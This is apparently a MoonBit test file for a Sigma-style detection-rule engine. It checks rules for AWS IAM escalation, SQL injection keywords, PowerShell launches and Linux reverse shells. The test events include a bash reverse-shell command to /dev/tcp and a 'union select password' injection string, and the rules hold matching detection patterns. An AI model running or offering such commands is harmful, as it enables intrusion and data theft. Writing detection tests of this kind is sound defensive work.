///|
test "evaluate nested JSON, array fields, null, and exists" {
  let yaml =
    #|title: CloudTrail IAM Escalation
    #|logsource:
    #|  product: aws
    #|  service: cloudtrail
    #|detection:
    #|  selection_event:
    #|    eventSource: iam.amazonaws.com
    #|    eventName:
    #|      - AttachUserPolicy
    #|      - PutUserPolicy
    #|  selection_actor:
    #|    userIdentity.type: AssumedRole
    #|    tags|contains|all:
    #|      - prod
    #|      - privileged
    #|  filter_no_error:
    #|    errorCode: null
    #|    requestParameters|exists: true
    #|  condition: selection_event and selection_actor and filter_no_error
  let rule = @moonsigma.parse_rule(yaml)
  let ev_hit : Json = {
    "eventSource": "iam.amazonaws.com",
    "eventName": "AttachUserPolicy",
    "userIdentity": { "type": "AssumedRole" },
    "tags": ["env:prod", "role:privileged"],
    "requestParameters": { "userName": "alice" },
  }
  let res = @moonsigma.evaluate_with_trace(rule, ev_hit)
  assert_true(res.matched)
  assert_eq(res.rule_title, "CloudTrail IAM Escalation")
  let ev_miss : Json = {
    "eventSource": "iam.amazonaws.com",
    "eventName": "AttachUserPolicy",
    "userIdentity": { "type": "AssumedRole" },
    "tags": ["env:prod", "role:privileged"],
    "errorCode": "AccessDenied",
    "requestParameters": { "userName": "alice" },
  }
  assert_false(@moonsigma.evaluate(rule, ev_miss))
}

///|
test "evaluate keyword selection across nested fields" {
  let yaml =
    #|title: SQL Injection Keyword
    #|detection:
    #|  keywords:
    #|    - 'UNION SELECT'
    #|    - 'OR 1=1'
    #|  condition: keywords
  let rule = @moonsigma.parse_rule(yaml)
  let ev : Json = {
    "method": "GET",
    "req": { "query": "id=10 union select password from users" },
  }
  let res = @moonsigma.evaluate_with_trace(rule, ev)
  assert_true(res.matched)
  assert_eq(
    res.selection_traces[0].fields[0].matched_value,
    Some("UNION SELECT"),
  )
}

///|
test "RuleEngine filters by logsource and evaluates batch" {
  let rules_yaml =
    #|---
    #|title: Win PS
    #|level: high
    #|logsource:
    #|  product: windows
    #|  category: process_creation
    #|detection:
    #|  sel:
    #|    Image|endswith: '\powershell.exe'
    #|  condition: sel
    #|---
    #|title: Linux Shell
    #|level: medium
    #|logsource:
    #|  product: linux
    #|detection:
    #|  sel:
    #|    cmd|re: '/dev/tcp/'
    #|  condition: sel
  let engine = @moonsigma.RuleEngine::new()
  assert_eq(engine.add_yaml(rules_yaml), 2)
  assert_eq(engine.rule_count(), 2)
  let events : Array[Json] = [
    { "Image": "C:\\Windows\\powershell.exe" },
    { "cmd": "bash -i >& /dev/tcp/1.2.3.4/4444" },
    { "Image": "C:\\Windows\\notepad.exe" },
  ]
  let win_ls : @moonsigma.LogSource = {
    product: Some("windows"),
    category: Some("process_creation"),
    service: None,
    definition: None,
  }
  let win_alerts = engine.evaluate_batch(events, logsource=win_ls)
  assert_eq(win_alerts.length(), 1)
  assert_eq(win_alerts[0].0, 0)
  assert_eq(win_alerts[0].1[0].rule_title, "Win PS")
  let all_alerts = engine.evaluate_batch(events)
  assert_eq(all_alerts.length(), 2)
}
